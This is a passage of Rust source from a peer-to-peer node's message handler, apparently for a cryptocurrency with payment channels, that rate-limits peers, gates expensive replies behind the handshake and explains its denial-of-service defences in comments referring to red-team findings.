                    // Same rule as above: we serve nothing, we do not disconnect.
                    let mut seen: HashSet<u32> = HashSet::new();
                    let unique: Vec<u32> = indices
                        .into_iter()
                        .take(MAX_SERVED_ITEMS)
                        .filter(|i| seen.insert(*i))
                        .collect();

                    // Loading the block (opening a file, reading, cloning)
                    // came before the handshake: an anonymous peer made the
                    // node do a disk read under the global lock for zero bytes
                    // served. We require it first.
                    //
                    // And the peer's budget across requests, shared with
                    // `getdata`: the block is read only while it is above
                    // zero, and its whole size is taken from it.
                    let now = Instant::now();
                    // The peer's own budget decides; the node-wide one was
                    // waited for before, and is charged as a debt (round 6,
                    // `arch`).
                    let room = g.peers.get(&id).map_or(0, |p| {
                        p.getdata_bucket
                            .level(now, GETDATA_BUCKET_MAX, GETDATA_RATE_PER_SEC)
                    });
                    if handshaked && room == 0 {
                        self.stats.getdata_throttled.fetch_add(1, Ordering::Relaxed);
                    }
                    if handshaked && room > 0 {
                        if let Some(b) = g.chain.block_by_id(&block) {
                            // Charged the whole block it read, whatever it
                            // then sends: an empty or wrong request still
                            // made us read it.
                            let whole = b.encode().len() as u64;
                            if let Some(p) = g.peers.get_mut(&id) {
                                p.getdata_bucket.spend(
                                    whole,
                                    now,
                                    GETDATA_BUCKET_MAX,
                                    GETDATA_RATE_PER_SEC,
                                );
                            }
                            g.getdata_global.spend(
                                whole,
                                now,
                                GETDATA_GLOBAL_MAX,
                                GETDATA_GLOBAL_RATE_PER_SEC,
                            );
                            let mut txs = Vec::new();
                            let mut budget = if handshaked { REPLY_BYTE_BUDGET } else { 0 };
                            let mut valid = true;
                            for i in &unique {
                                match b.transactions.get(*i as usize) {
                                    Some(t) => {
                                        let size = t.encode().len();
                                        if size > budget {
                                            break;
                                        }
                                        budget -= size;
                                        txs.push(t.clone());
                                    }
                                    None => {
                                        valid = false;
                                        break;
                                    }
                                }
                            }
                            if valid && !txs.is_empty() {
                                outgoing.push(Outgoing {
                                    peer: id,
                                    message: Message::BlockTxn { block, txs },
                                });
                            }
                        }
                    }
                }

                Message::BlockTxn { block, txs } => {
                    let waiting = g.peers.get_mut(&id).and_then(|p| p.pending.remove(&block));
                    if let Some((c, asked)) = waiting {
                        let ids = Self::ids_with(&g, id);
                        let available = Self::useful_mempool_txs(&g.mempool, &c, ids);
                        match Reconstruction::from_compact(&c, &available)
                            .and_then(|r| r.without(&asked).complete(txs))
                        {
                            Ok(b) => {
                                // The transactions that complete a body we
                                // asked for: this peer is delivering it.
                                if let Some(p) = g.peers.get_mut(&id) {
                                    p.note_body_delivered(&block);
                                }
                                drop_peer =
                                    !Self::integrate(&mut g, &b, &self.stats, &mut outgoing, id);
                            }
                            Err(_) => {
                                outgoing.push(Outgoing {
                                    peer: id,
                                    message: Message::GetData(vec![InvItem {
                                        kind: InvKind::Block,
                                        hash: block,
                                    }]),
                                });
                            }
                        }
                    }
                }

                Message::Tx(t) if !handshaked => {
                    // A transaction pushed before the handshake costs nothing:
                    // it is not read. See `Message::Block`.
                    let _ = t;
                }

                Message::Tx(t) => {
                    self.stats.txs_received.fetch_add(1, Ordering::Relaxed);
                    // --- Defense: the peer's budget, debited BEFORE any
                    // expensive computation, and IN PROPORTION to the
                    // verification work.
                    //
                    // # The two defects this debit closes
                    //
                    // 1. Replay (red team 8b, 1st campaign). To know whether a
                    //    transaction is new, one first needs its identifier
                    //    `t.txid()`, a hash of the whole transaction. By
                    //    replaying a large, already-known transaction, a peer
                    //    forced this computation for every message. So we debit
                    //    BEFORE the hash.
                    // 2. Verification (red team 8b, 2nd campaign). A transaction
                    //    costs one post-quantum signature PER INPUT, under the
                    //    global lock. Nothing bounds the number of inputs (only
                    //    weight does, ~271), and the old budget counted one unit
                    //    PER TRANSACTION: a transaction with many inputs, or a
                    //    flood of them, held the lock far longer. So we debit in
                    //    proportion to the inputs.
                    //
                    // The cost is capped at the bucket: the largest valid
                    // transaction drains the budget but is never refused. Beyond
                    // the budget, we DEFER without banning — a consolidation with
                    // many inputs can be perfectly honest, and the old ban on
                    // overrun could exclude a legitimate relay (a peer's score
                    // never decreases). The peer will resend when its bucket
                    // refills. A really invalid transaction, on the other hand,
                    // is always penalized further down (`tx_invalid_in_itself`).
                    // A policy input can make us verify up to eight
                    // signatures: it is charged the keys on the path its
                    // witness names, read without any lookup or hash.
                    let cost = t
                        .inputs
                        .iter()
                        .map(|i| crate::policy::verifications_claimed(&i.witness))
                        .sum::<u64>()
                        .clamp(1, TX_BUCKET_MAX);
                    let mut allowed = g
                        .peers
                        .get_mut(&id)
                        .map(|p| {
                            p.tx_bucket.allow_with(
                                cost,
                                Instant::now(),
                                TX_BUCKET_MAX,
                                TX_RATE_PER_SEC,
                            )
                        })
                        .unwrap_or(false);
                    // --- A transaction **we asked for** is served, whatever
                    // its size (0.4.9).
                    //
                    // The budget bounds what a peer pushes unasked. What we
                    // ask for is bounded already: by the budget, when asked
                    // (see the `Inv` arm). Refusing the answer only made us
                    // ask again at the next offer: in the lab, consolidations
                    // of a hundred inputs crossed the network one per offer,
                    // twelve of them in half an hour. Served, a heavy answer
                    // empties the budget instead, which slows down what we ask
                    // this peer next. An answer is served once: sent again, it
                    // is unsolicited. Recognizing it costs one hash, and only
                    // while a request is outstanding.
                    let mut asked = false;
                    if !allowed {
                        let now = Instant::now();
                        asked = g
                            .peers
                            .get_mut(&id)
                            .map(|p| {
                                let asked = !p.requested_txs.is_empty()
                                    && p.requested_txs.remove(&t.txid()).is_some();
                                if asked {
                                    p.tx_bucket.drain(now);
                                    p.last_delivered = now;
                                }
                                asked
                            })
                            .unwrap_or(false);
                        if asked {
                            self.stats
                                .solicited_over_budget
                                .fetch_add(1, Ordering::Relaxed);
                            allowed = true;
                        }
                    }
                    if !allowed {
                        // Budget overrun, two distinct cases:
                        // - small transaction: the peer sends too many MESSAGES,
                        //   it is a flood. We penalize, as always.
                        // - large transaction (many inputs): a single message
                        //   asked for a lot of work at once. It may be honest
                        //   (consolidation). We DEFER without banning — the peer
                        //   will resend when its bucket refills — because a ban
                        //   score never decreases and a legitimate relay would
                        //   end up excluded.
                        // In both cases: neither verification nor relay. The work
                        // is bounded because we stop here.
                        //
                        // What we asked for never comes this far: see above.
                        if cost <= FLOOD_INPUT_THRESHOLD {
                            if let Some(p) = g.peers.get_mut(&id) {
                                p.ban_score = p.ban_score.saturating_add(MISCONDUCT_MALFORMED);
                                if p.ban_score >= BAN_THRESHOLD {
                                    report_banned(&self.stats, p, "transactions beyond its budget");
                                    drop_peer = true;
                                }
                            }
                        }
                    } else {
                        let txid = t.txid();
                        if let Some(p) = g.peers.get_mut(&id) {
                            if p.requested_txs.remove(&txid).is_some() {
                                asked = true;
                                // It answered something we asked for: it is
                                // not a withholder, however slow a block body
                                // of its may be. See `Peer::last_delivered`.
                                p.last_delivered = Instant::now();
                            }
                        }
                        let is_new = !g.mempool.contains(&txid);
                        let height = g.chain.height();
                        // On a reference, never on a copy: duplicating the UTXO
                        // set for every transaction received cost hundreds of
                        // mebibytes per message on a real chain, under the
                        // global lock — a chatty peer was enough to freeze the
                        // node. The reborrow `&mut *g` splits the fields of the
                        // guard.
                        let shared = &mut *g;
                        let result = if is_new {
                            shared
                                .mempool
                                .accept(&t, &shared.chain.utxo, network, height)
                        } else {
                            // Already known: nothing to revalidate, nothing to
                            // relay.
                            Err(crate::mempool::MempoolError::AlreadyPresent)
                        };
                        match result {
                            Ok(txid) => {
                                // It is in the pool now: forget any earlier
                                // full-pool refusal of it.
                                g.full_pool_rejected.remove(&txid);
                                if let Some(p) = g.peers.get_mut(&id) {
                                    p.last_useful = Some(Instant::now());
                                }
                                // To established peers only, like every
                                // announcement: see `announce_tx`.
                                let others: Vec<u64> = g
                                    .peers
                                    .iter()
                                    .filter(|(p, e)| **p != id && e.handshaked)
                                    .map(|(p, _)| *p)
                                    .collect();
                                for p in others {
                                    outgoing.push(Outgoing {
                                        peer: p,
                                        message: Message::Inv(vec![InvItem {
                                            kind: InvKind::Tx,
                                            hash: txid,
                                        }]),
                                    });
                                }
                                Self::adopt_orphans(&mut g, txid, &self.stats, &mut outgoing);
                            }
                            Err(crate::mempool::MempoolError::UnconfirmedDependency(_)) => {
                                // Its parent has not reached us yet: it waits for
                                // it, instead of being forgotten until the next
                                // offer.
                                g.orphans.add((*t).clone(), id, Instant::now());
                            }
                            Err(e) => {
                                // Refused for a reason only a change on our
                                // side can lift, so it is not downloaded again
                                // at every offer (0.4.9 offered every two
                                // minutes).
                                //
                                // A rate refusal is decided before any
                                // signature, on this copy's weight: it is
                                // remembered by id only if the witness has
                                // the sizes every valid copy has. A padded
                                // copy refused here, then remembered, kept the
                                // honest one from ever being fetched while the
                                // pool stayed full — a penalty included.
                                let rememberable =
                                    !matches!(
                                        e,
                                        crate::mempool::MempoolError::FullAndUnderpaid
                                            | crate::mempool::MempoolError::FeeRateTooLow { .. }
                                    ) || g.mempool.witness_is_canonical(&t, &g.chain.utxo);
                                match &e {
                                    // A full pool is lifted not by a mere block
                                    // but by room: this refusal is remembered
                                    // across blocks, with the rate and size it
                                    // was refused at, and the transaction is
                                    // asked for again only once the pool could
                                    // take it. See `full_pool_rejected` and
                                    // `should_request_tx`.
                                    crate::mempool::MempoolError::FullAndUnderpaid
                                        if rememberable =>
                                    {
                                        let size = t.encode().len();
                                        let rate = g
                                            .mempool
                                            .apparent_fee_rate(&t, &g.chain.utxo)
                                            .unwrap_or(0);
                                        if g.full_pool_rejected.len() >= MAX_RECENT_REJECTS
                                            && !g.full_pool_rejected.contains_key(&txid)
                                        {
                                            g.full_pool_rejected.retain(|_, r| {
                                                height.saturating_sub(r.2)
                                                    < FULL_POOL_REFUSAL_BLOCKS
                                            });
                                        }
                                        if g.full_pool_rejected.len() >= MAX_RECENT_REJECTS
                                            && !g.full_pool_rejected.contains_key(&txid)
                                        {
                                            if let Some(evict) =
                                                g.full_pool_rejected.keys().next().copied()
                                            {
                                                g.full_pool_rejected.remove(&evict);
                                            }
                                        }
                                        g.full_pool_rejected.insert(txid, (rate, size, height));
                                    }
                                    // A conflict or a fee below the floor can be
                                    // cleared by the next block; remembered only
                                    // until the tip moves.
                                    //
                                    // Not when it is this copy's witness that
                                    // kept a penalty from replacing another
                                    // (`conflict_is_of_this_copy`).
                                    crate::mempool::MempoolError::SpendConflict(_)
                                        if g.mempool.conflict_is_of_this_copy(&t) => {}
                                    crate::mempool::MempoolError::SpendConflict(_)
                                    | crate::mempool::MempoolError::FeeRateTooLow { .. }
                                        if rememberable =>
                                    {
                                        let tip = g.chain.tip_id();
                                        if g.rejected_at != tip
                                            || g.rejected.len() >= MAX_RECENT_REJECTS
                                        {
                                            g.rejected.clear();
                                            g.rejected_at = tip;
                                        }
                                        g.rejected.insert(txid);
                                    }
                                    _ => {}
                                }
                                // A rejected transaction is not necessarily an
                                // aggression: it may already be known, or spend
                                // an output that a block has just consumed. But a
                                // bad signature, a key that does not match the
                                // lock, an incorrect form or a value not conserved
                                // can only come from a peer that fabricated it.
                                if Self::tx_invalid_in_itself(&e)
                                    && !forfeit_too_soon(network, height, asked, &e)
                                {
                                    if let Some(p) = g.peers.get_mut(&id) {
                                        p.ban_score = p.ban_score.saturating_add(MISCONDUCT_BAD_TX);
                                        if p.ban_score >= BAN_THRESHOLD {
                                            report_banned(&self.stats, p, "invalid transaction");
                                            drop_peer = true;
                                        }
                                    }
                                }
                            }
                        }
                    }
                    // The budget this message did not use asks for what
                    // waits, in the same breath.
                    if let Some(m) = Self::request_waiting_txs(&mut g, id, Instant::now()) {
                        outgoing.push(Outgoing {
                            peer: id,
                            message: m,
                        });
                    }
                }

                Message::GetAddr if !handshaked => {
                    // Serving the address book before the handshake offered an
                    // anonymous scanner every known address, and an
                    // amplification of about 600x (24 bytes requested, up to
                    // 16 KB returned) built under the global lock — which the
                    // rest of the code already refuses ("nothing is read before
                    // the handshake"). GetAddr is aligned with GetHeaders. Red
                    // team 8b.
                }

                Message::GetAddr => {
                    // Even after the handshake, the reply is bounded by the
                    // bucket: its actual size is debited, so that a burst of
                    // `getaddr` does not turn into a bandwidth amplification
                    // under the lock.
                    let mut v = g.book.to_announce(crate::wire::MAX_ADDR);
                    let local = g.book.allows_local();
                    if v.len() < crate::wire::MAX_ADDR {
                        for p in g.peers.values() {
                            // ONLY the OUTBOUND peers: their `addr` carries the
                            // real listening port, hence a reachable address.
                            // An inbound peer is known by its ephemeral source
                            // port, which is unusable: broadcasting it polluted
                            // the address books of the whole network with dead
                            // addresses.
                            if !p.outbound {
                                continue;
                            }
                            if let SocketAddr::V4(a) = p.addr {
                                let n = crate::wire::NetAddr {
                                    ip: a.ip().octets(),
                                    port: a.port(),
                                    last_seen: unix_now(),
                                };
                                // --- A home address stays at home (0.4.7).
                                //
                                // An outbound peer on the local network — a
                                // wallet told to use the Raspberry next to it —
                                // was handed to every node asking for
                                // addresses: a private address published, and
                                // a hint about the owner's home network. The
                                // address book already refused those ranges;
                                // this reply bypassed it.
                                if !crate::addr::routable(n.ip, local) {
                                    continue;
                                }
                                if !v.iter().any(|x| x.ip == n.ip && x.port == n.port) {
                                    v.push(n);
                                }
                            }
                            if v.len() >= crate::wire::MAX_ADDR {
                                break;
                            }
                        }
                    }
                    if !v.is_empty() {
                        // ~20 bytes per address; we debit the served size from
                        // the peer's snapshot bucket. Beyond the budget, we do
                        // not reply: the peer waits, the node does not wear
                        // itself out.
                        let cost = (v.len() as u64).saturating_mul(20);
                        let allowed = g
                            .peers
                            .get_mut(&id)
                            .map(|p| p.snapshot_bucket.allow(cost, Instant::now()))
                            .unwrap_or(false);
                        if allowed {
                            outgoing.push(Outgoing {
                                peer: id,
                                message: Message::Addr(v),
                            });
                        }
                    }
                    // The onion names, to a protocol-4 peer only: a version-3
                    // node takes an unknown command for a malformed frame.
                    let modern = g
                        .peers
                        .get(&id)
                        .map(|p| p.handshaked && p.version >= crate::wire::ONION_ADDR_VERSION)
                        .unwrap_or(false);
                    if modern {
                        let mut o = g.onions.to_announce(crate::wire::MAX_ADDR - 1);
                        if let Some(own) = self.own_onion() {
                            o.retain(|a| a.name != own.name);
                            o.insert(0, own);
                        }
                        if !o.is_empty() {
                            let cost = (o.len() as u64).saturating_mul(70);
                            let allowed = g
                                .peers
                                .get_mut(&id)
                                .map(|p| p.snapshot_bucket.allow(cost, Instant::now()))
                                .unwrap_or(false);
                            if allowed {
                                outgoing.push(Outgoing {
                                    peer: id,
                                    message: Message::OnionAddr(o),
                                });
                            }
                        }
                    }
                }

                Message::Addr(v) if !handshaked => {
                    // Same rule as `getaddr`: nothing is read before the
                    // handshake. With the address book full, each address from a
                    // new group makes us scan every group to evict one — nearly
                    // eight milliseconds of global lock per sixteen-kibibyte
                    // frame, with no bucket. No honest peer announces addresses
                    // before having introduced itself.
                    let _ = v;
                }

                Message::Addr(v) => {
                    // The addresses come from a stranger: the address book
                    // applies its own rules — routability, cap per group — and
                    // nothing else is done with this message. In particular, we
                    // never dial an address because a peer suggested it: the
                    // maintenance loop decides.
                    //
                    // Each address goes through the peer's bucket: see
                    // [`ADDR_RATE_PER_SEC`]. The bucket is consulted before the
                    // address book, hence before any scan.
                    let now = unix_now();
                    let instant = Instant::now();
                    let Shared {
                        ref mut book,
                        ref mut peers,
                        ref mut addr_from_inbound,
                        ..
                    } = *g;
                    if let Some(peer) = peers.get_mut(&id) {
                        let source = (inbound_group(peer.addr), is_loopback(peer.addr));
                        for a in v.into_iter().take(crate::wire::MAX_ADDR) {
                            if !peer.addr_bucket.allow_with(
                                1,
                                instant,
                                ADDR_BUCKET_MAX,
                                ADDR_RATE_PER_SEC,
                            ) {
                                self.stats.addresses_ignored.fetch_add(1, Ordering::Relaxed);
                                break;
                            }
                            if !Self::may_write_address(peer, addr_from_inbound, source, instant) {
                                self.stats.addresses_ignored.fetch_add(1, Ordering::Relaxed);
                                break;
                            }
                            // An address announced as seen in the future would
                            // be a way to get ahead of all the others.
                            let mut a = a;
                            a.last_seen = a.last_seen.min(now);
                            // Only a new address counts: a peer passing on
                            // the addresses we already know, then its own,
                            // must not have spent its share on the first
                            // (red-team campaign 8, third round).
                            let known = book.contains(&a);
                            if book.add(a, now) && !known {
                                Self::wrote_address(peer, addr_from_inbound, source);
                            }
                        }
                    }
                }
                Message::OnionAddr(v) if !handshaked => {
                    let _ = v;
                }
                Message::OnionAddr(v) => {
                    // Same rules as `addr`: the peer's bucket first, then the
                    // book, and nothing is dialed because a peer said so.
                    let now = unix_now();
                    let instant = Instant::now();
                    // And the same bounds on what a stranger who called us
                    // writes, shared with `addr` (red-team campaign 8: one
                    // caller filled the whole onion book).
                    let Shared {
                        ref mut onions,
                        ref mut peers,
                        ref mut addr_from_inbound,
                        ..
                    } = *g;
                    if let Some(peer) = peers.get_mut(&id) {
                        let source = (inbound_group(peer.addr), is_loopback(peer.addr));
                        // A peer reached at an onion name is a source of its
                        // own: every stand-in shares one IPv6 prefix.
                        let onion_key = if peer.outbound && is_onion_label(peer.addr) {
                            onion_source_of_label(peer.addr)
                        } else {
                            onion_source(source)
                        };
                        for a in v.into_iter().take(crate::wire::MAX_ADDR) {
                            if !peer.addr_bucket.allow_with(
                                1,
                                instant,
                                ADDR_BUCKET_MAX,
                                ADDR_RATE_PER_SEC,
                            ) || !Self::may_write_address(
                                peer,
                                addr_from_inbound,
                                source,
                                instant,
                            ) || (peer.outbound && peer.onion_added >= ONION_NEW_PER_OUTBOUND)
                            {
                                self.stats.addresses_ignored.fetch_add(1, Ordering::Relaxed);
                                break;
                            }
                            let mut a = a;
                            a.last_seen = a.last_seen.min(now);
                            if onions.add_from(a, now, onion_key) {
                                Self::wrote_address(peer, addr_from_inbound, source);
                                peer.onion_added = peer.onion_added.saturating_add(1);
                            }
                        }
                    }
                }
                // An entry point we called says why it does not take us.
                // Read from a peer we dialed only, before its handshake, and
                // only at a bootstrap address: the explanation of a refusal,
                // nothing more. Any address learned from gossip could send
                // one too.
                Message::Reject {
                    ref command,
                    ref reason,
                } => {
                    let dialed = g
                        .peers
                        .get(&id)
                        .filter(|p| p.outbound && !handshaked)
                        .map(|p| p.addr)
                        .filter(|a| self.is_entry_point(*a));
                    if let (Some(addr), Some(code), "version") =
                        (dialed, refusal_code(reason), command.as_str())
                    {
                        let told = g
                            .entry_refusals
                            .get(code)
                            .is_some_and(|(a, at)| *a == addr && at.elapsed() < REFUSAL_MEMORY);
                        g.entry_refusals.insert(code, (addr, Instant::now()));
                        // Not before the entry point takes us again.
                        let wait = refusal_wait(code, jitter_seed());
                        self.delay_dial(&mut g, addr, Instant::now(), false, wait);
                        if !told {
                            if let Some(why) = refusal_explanation(code) {
                                eprintln!("  entry point {addr} refused this connection: {why}");
                            }
                        }
                    }
                }

                // --- Where name owners can be reached (protocol 6).
                //
                // Checked off the lock: the signature costs a post-quantum
                // verification. Only from a handshaked peer that speaks it.
                Message::Reach(r) => {
                    if reach_budget(&mut g, id) {
                        reach_in = Some(r);
                    }
                }
                Message::GetReach(owner) => {
                    if reach_budget(&mut g, id) {
                        if let Some(r) = held_reach(&g, &owner) {
                            outgoing.push(Outgoing {
                                peer: id,
                                message: Message::Reach(Box::new(r.clone())),
                            });
                        }
                    }
                }

                // --- Seals of channels (protocol 8). Put on a desk of their
                // own, off this lock: see `seals`. From a peer that did not
                // announce it, they are what any unknown command is.
                Message::Seal(_) | Message::GetSeals(_) | Message::Seals(_) => {
                    if let Some(p) = g.peers.get_mut(&id).filter(|p| p.handshaked) {
                        if reads_seals(p.version) {
                            seals_in = Some(msg);
                        } else {
                            p.ban_score = p.ban_score.saturating_add(MISCONDUCT_MALFORMED);
                            drop_peer = true;
                        }
                    }
                }

                // --- Fast sync: serving a snapshot.
                //
                // Like any expensive message, these replies require the
                // handshake: serving an entire UTXO set to an anonymous
                // connection would bring an amplification down to the price of
                // one `connect()`.
                Message::GetSnapshot => {
                    if handshaked {
                        refresh_snapshot(&mut g);
                        if let Some(c) = &g.snapshot_cache {
                            outgoing.push(Outgoing {
                                peer: id,
                                message: Message::SnapshotInfo {
                                    height: c.height,
                                    tip: c.announced_tip,
                                    commitment: c.commitment,
                                    size: c.bytes.len() as u64,
                                    chunks: crate::fast_sync::chunk_count(c.bytes.len()),
                                },
                            });
                        }
                        // No snapshot (chain too short): we reply nothing. The
                        // requester will look elsewhere.
                    }
                }
                Message::GetSnapshotChunk { index } => {
                    if handshaked {
                        refresh_snapshot(&mut g);
                        // Measure first, copy afterwards: the bucket must be
                        // consulted **before** the mebibyte of copying,
                        // otherwise it would protect against nothing.
                        let size = g
                            .snapshot_cache
                            .as_ref()
                            .map(|c| crate::fast_sync::chunk(&c.bytes, index).len())
                            .unwrap_or(0);
                        let allowed = size > 0
                            && g.peers
                                .get_mut(&id)
                                .map(|p| p.snapshot_bucket.allow(size as u64, Instant::now()))
                                .unwrap_or(false);
                        if allowed {
                            if let Some(c) = &g.snapshot_cache {
                                let chunk = crate::fast_sync::chunk(&c.bytes, index);
                                outgoing.push(Outgoing {
                                    peer: id,
                                    message: Message::SnapshotChunk {
                                        index,
                                        data: chunk.to_vec(),
                                    },
                                });
                            }
                        }
                        // Beyond the granted rate, we serve nothing and do not
                        // disconnect: an honest client slows down and resumes.
                    }
                }
                // A server does not receive snapshot replies: we ignore them.
                Message::SnapshotInfo { .. } | Message::SnapshotChunk { .. } => {}

                // A payment-channel message. Gated three ways: the handshake
                // must be complete, the peer must have advertised the channel
                // capability (otherwise it is unsolicited misconduct), and it
                // must stay within its per-peer rate. The decoded bytes are
                // handed to the channel component after the lock is released,
                // never under it.
                // Channels open with policies: on regtest from the start, on
                // testnet once the tip has reached the activation height,
                // never on mainnet. Before that this message gets what 0.4.9
                // gave it as an unknown command — malformed, and the link is
                // cut — unless the peer follows the activation, and may just
                // be ahead of us: then it is ignored.
                Message::Channel(_) if !crate::policy::reached(network, g.chain.height()) => {
                    if let Some(p) = g.peers.get_mut(&id) {
                        if channel_message_is_malformed(network, p.version) {
                            p.ban_score = p.ban_score.saturating_add(MISCONDUCT_MALFORMED);
                            drop_peer = true;
                        }
                    }
                }
                Message::Channel(bytes) => {
                    let (hs, cap, legacy) = g
                        .peers
                        .get(&id)
                        .map(|p| {
                            (
                                p.handshaked,
                                channel_link(network, p),
                                crate::wire::user_agent_advertises_legacy_channels(&p.user_agent),
                            )
                        })
                        .unwrap_or((false, false, false));
                    if !hs {
                        // Pre-handshake: ignored, like every other expensive
                        // message, without penalty.
                    } else if !cap && legacy {
                        // A node of the earlier channel protocol, whose frames
                        // went in clear: it advertised what it speaks, and we
                        // speak another. Refused without blame; its opens
                        // simply go unanswered.
                    } else if !cap {
                        // The peer never told us it speaks the protocol, yet
                        // sent a channel message: unsolicited.
                        channel_penalty = MISCONDUCT_CHANNEL;
                    } else {
                        let now = Instant::now();
                        let allowed = g
                            .peers
                            .get_mut(&id)
                            .map(|p| {
                                p.chan_bucket
                                    .allow_with(1, now, CHAN_BUCKET_MAX, CHAN_RATE_PER_SEC)
                            })
                            .unwrap_or(false);
                        if allowed {
                            let link = g.peers.get(&id).map(|p| ChannelLink {
                                outbound: p.outbound,
                                local_nonce,
                                remote_nonce: p.remote_nonce.unwrap_or(0),
                                splices: crate::wire::user_agent_advertises_splices(&p.user_agent),
                                seals: crate::wire::user_agent_advertises_seals(&p.user_agent),
                            });
                            channel_in = link.map(|l| (bytes, l));
                        }
                        // The read loop waited for the budget
                        // (`wait_channel_budget`): beyond it, only a message
                        // handed in some other way is dropped.
                    }
                }
            }
        } // --- lock released here, before any network write ---

        if let Some(old) = replaced_peer {
            self.disconnect(old);
        }

        // The channel component runs off the chain lock, so it is free to sign
        // and verify. An unsolicited message is penalized the same way.
        //
        // `penalize` answers whether the peer may stay. Read the other way
        // round, the first rejected channel message cut the link, while a peer
        // already past the threshold was kept: a payment that crossed the
        // peer's own was enough to drop the link, and the reestablish that
        // followed each reconnection crossed again, so the link fell at every
        // reconnection (D14).
        if channel_penalty > 0 && !self.penalize(id, channel_penalty, "unsolicited channel message")
        {
            drop_peer = true;
        }
        if let Some((bytes, link)) = channel_in {
            if let Some(sink) = self.channel_sink() {
                let outcome = sink.deliver(id, &link, &bytes);
                if outcome.penalize > 0
                    && !self.penalize(id, outcome.penalize, "channel misconduct")
                {
                    drop_peer = true;
                }
                for payload in outcome.replies {
                    outgoing.push(Outgoing {
                        peer: id,
                        message: Message::Channel(payload),
                    });
                }
            }
        }
        // A channel-capable peer that just finished the handshake: the channel
        // component starts its session with it.
        if let Some(link) = channel_peer_ready {
            if let Some(sink) = self.channel_sink() {
                for frame in sink.on_peer_connected(id, &link) {
                    self.send_channel(id, frame);
                }
            }
        }
        // Blocks connected during this handler are scanned by the channel
        // watcher here, off the chain lock, so a penalty or sweep may be built
        // and broadcast without holding it.
        self.scan_connected_blocks_for_channels();

        if let Some(r) = reach_in {
            match self.accept_reach(*r, Some(id)) {
                ReachVerdict::Forged => {
                    if !self.penalize(id, MISCONDUCT_MALFORMED, "forged reach announcement") {
                        drop_peer = true;
                    }
                }
                ReachVerdict::Kept | ReachVerdict::Ignored | ReachVerdict::Deferred => {}
            }
        }

        if seal_peer {
            self.seal_peer_joined(id);
        }
        if let Some(m) = seals_in {
            match self.seal_message(id, m) {
                Ok(answer) => outgoing.extend(answer.map(|message| Outgoing { peer: id, message })),
                Err(points) => {
                    if !self.penalize(id, points, "seals nobody asked for") {
                        drop_peer = true;
                    }
                }
            }
        }

        for mut e in outgoing {
            let writer = {
                let mut g = self.shared.lock().unwrap();
                match for_peer(&g, e.peer, &e.message) {
                    ForPeer::Unchanged => {}
                    ForPeer::Part(m) => e.message = m,
                    ForPeer::Withheld => continue,
                }
                // A requested body is noted, so we know whether it arrives —
                // within the limit of in-flight slots, as everywhere. A header
                // request too: only an expected reply will be read.
                g.peers.get_mut(&e.peer).map(|p| {
                    p.note_sent(&e.message, Instant::now());
                    p.writer.clone()
                })
            };
            if let Some(s) = writer {
                let frame = frame_of(&e.message, self.magic);
                if must_deliver(&e.message) {
                    // Recorded as sent just above: it must not be dropped.
                    let _ = s.push_force(frame);
                } else if matches!(e.message, Message::Pong(_)) {
                    // On the control lane, never waiting: a pong behind
                    // megabytes of relayed data, or a read loop held until
                    // they leave, made a live node look silent to a peer on a
                    // slow link. Bounded by the ping budget and the lane's
                    // cap; one lost is asked for again.
                    if s.push_control(frame) != Push::Queued {
                        self.stats.outbox_dropped.fetch_add(1, Ordering::Relaxed);
                    }
                } else if e.peer == id {
                    // A reply to the peer whose message we are handling: if it
                    // asks faster than it reads, it waits — only its own read
                    // loop is held, as before, and nobody else.
                    if s.push_wait(frame) != Push::Queued {
                        self.stats.outbox_dropped.fetch_add(1, Ordering::Relaxed);
                    }
                } else {
                    // A relay to another peer: never wait for it, or a slow
                    // peer would stop us reading this one.
                    self.queue(&s, frame);
                }
            }
        }

        !drop_peer
    }

    /// Whether an announced transaction is worth requesting from a peer.
    ///
    /// It is skipped when it is already in the pool, already held as an orphan
    /// waiting for its parent (so a waiting orphan is not fetched again at
    /// every offer), refused until the next block for a conflict or a fee
    /// floor, or refused for lack of room and the pool still could not take it
    /// ([`Mempool::would_admit`]). The last check is what stops a full pool
    /// from re-downloading, after every block, everything it had just refused.
    fn should_request_tx(g: &Shared, hash: &Hash256) -> bool {
        if g.mempool.contains(hash) || g.orphans.contains(hash) {
            return false;
        }
        // Confirmed lately: the peer has it no more, and an unanswered
        // request would hold a slot for a minute (R2-N1, see
        // `Mempool::confirmed_recently`). Skipped in the waiting queue too,
        // without a slot, so a fresh announcement behind thousands of stale
        // ones is asked for at the next refill.
        if g.mempool.confirmed_recently(hash) {
            return false;
        }
        if g.rejected_at == g.chain.tip_id() && g.rejected.contains(hash) {
            return false;
        }
        if let Some((rate, size, at)) = g.full_pool_rejected.get(hash) {
            let fresh = g.chain.height().saturating_sub(*at) < FULL_POOL_REFUSAL_BLOCKS;
            if fresh && !g.mempool.would_admit(*rate, *size) {
                return false;
            }
        }
        true
    }

    /// Requests, from peer `id`, the announced transactions that waited for
    /// its budget, as far as the budget now allows. Those that reached the
    /// pool meanwhile, or that it is not worth asking for (see
    /// [`Self::should_request_tx`]), are skipped.
    fn request_waiting_txs(g: &mut Shared, id: u64, now: Instant) -> Option<Message> {
        match g.peers.get(&id) {
            Some(p) if !p.announced_waiting.is_empty() && p.handshaked => {}
            _ => return None,
        }
        let room = g
            .peers
            .get_mut(&id)
            .map(|p| p.tx_request_room(now))
            .unwrap_or(0);
        let mut items = Vec::new();
        while items.len() < room {
            let Some(h) = g
                .peers
                .get_mut(&id)
                .and_then(|p| p.announced_waiting.pop_front())
            else {
                break;
            };
            let p = g.peers.get(&id)?;
            if p.requested_txs.contains_key(&h) || !Self::should_request_tx(g, &h) {
                continue;
            }
            if let Some(p) = g.peers.get_mut(&id) {
                p.requested_txs.insert(h, now);
            }
            items.push(InvItem {
                kind: InvKind::Tx,
                hash: h,
            });
        }
        (!items.is_empty()).then_some(Message::GetData(items))
    }

    /// Tries again the orphans waiting for `parent`, and those waiting for
    /// them in turn, now that `parent` is in the pool or in a block. Each one
    /// accepted is announced to the established peers but the one that sent
    /// it. Bounded by the orphan pool: each orphan is taken out once.
    fn adopt_orphans(g: &mut Shared, parent: Hash256, stats: &Stats, outgoing: &mut Vec<Outgoing>) {
        if g.orphans.is_empty() {
            return;
        }
        let mut queue = vec![parent];
        while let Some(p) = queue.pop() {
            for (tx, from) in g.orphans.take_children(&p) {
                let height = g.chain.height();
                let shared = &mut *g;
                match shared
                    .mempool
                    .accept(&tx, &shared.chain.utxo, shared.network, height)
                {
                    Ok(id) => {
                        stats.orphans_adopted.fetch_add(1, Ordering::Relaxed);
                        let others: Vec<u64> = g
                            .peers
                            .iter()
                            .filter(|(p, e)| **p != from && e.handshaked)
